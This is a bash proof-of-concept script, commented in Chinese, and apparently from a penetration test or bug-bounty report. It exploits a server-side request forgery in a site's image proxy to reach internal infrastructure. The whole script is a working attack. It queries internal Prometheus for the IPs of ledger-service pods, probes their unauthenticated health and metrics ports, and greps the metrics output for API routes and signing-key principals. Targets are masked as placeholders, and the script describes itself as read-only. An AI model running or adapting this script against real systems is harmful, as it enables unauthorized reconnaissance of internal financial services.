#!/usr/bin/env bash
# ledger 微服务运维端口未鉴权 —— 经图片代理 SSRF 内网只读探测
# 前置：<SITE> 存在 url 驱动的回显 SSRF；能经它访问内网 Prometheus 与 ledger pod
# 全程匿名、只读 GET，不做任何写入/资金操作

BASE='https://<SITE>'
PROXY="$BASE/cdn/images"
rnd(){ python3 -c "import random;print(''.join(random.choice('abcdef0123456789') for _ in range(10)))"; }

fetch(){  # $1 = 内网 URL
  curl -sS --noproxy '*' -m 20 -G --data-urlencode "url=$1" \
       "$PROXY/$(rnd)_x/" -o /tmp/ops.bin -w '%{http_code} %{size_download}\n'
  head -c 500 /tmp/ops.bin; echo
}

# 0) 阴性对照：不带 url，应返回站点自己的 404 模板（本例 7194B）
curl -sS --noproxy '*' -m 10 -o /dev/null -w 'baseline %{http_code} %{size_download}\n' \
  "$PROXY/$(rnd)_c/"

# 1) 从内网 Prometheus 现查 ledger 命名空间 pod IP（pod 会漂移，别写死）
fetch 'http://prometheus.<cluster>.<env>.<brand>.pro/api/v1/query?query=kube_pod_info{namespace="<app>-ledger"}'
# python 解析 data.result[].metric.pod / pod_ip

# 2) 运维端口逐个探
for hp in \
  "<ledger-api-ip>:9090/healthz" \
  "<ledger-api-ip>:9090/readyz" \
  "<ledger-api-ip>:9090/metrics" \
  "<sealer-ip>:9467/metrics" \
  "<verifier-ip>:9468/metrics" \
  "<notifier-ip>:9466/metrics" \
  "<capture-exporter-ip>:9465/metrics" ; do
    echo "=== $hp"
    fetch "http://$hp"
done

# 3) 从 ledger-api metrics 抽路由与签名主体
fetch "http://<ledger-api-ip>:9090/metrics" > /tmp/ledger_metrics.txt
grep -o 'route="[a-z_]*"' /tmp/ledger_metrics.txt | sort -u
grep 'key_verifications_total{' /tmp/ledger_metrics.txt
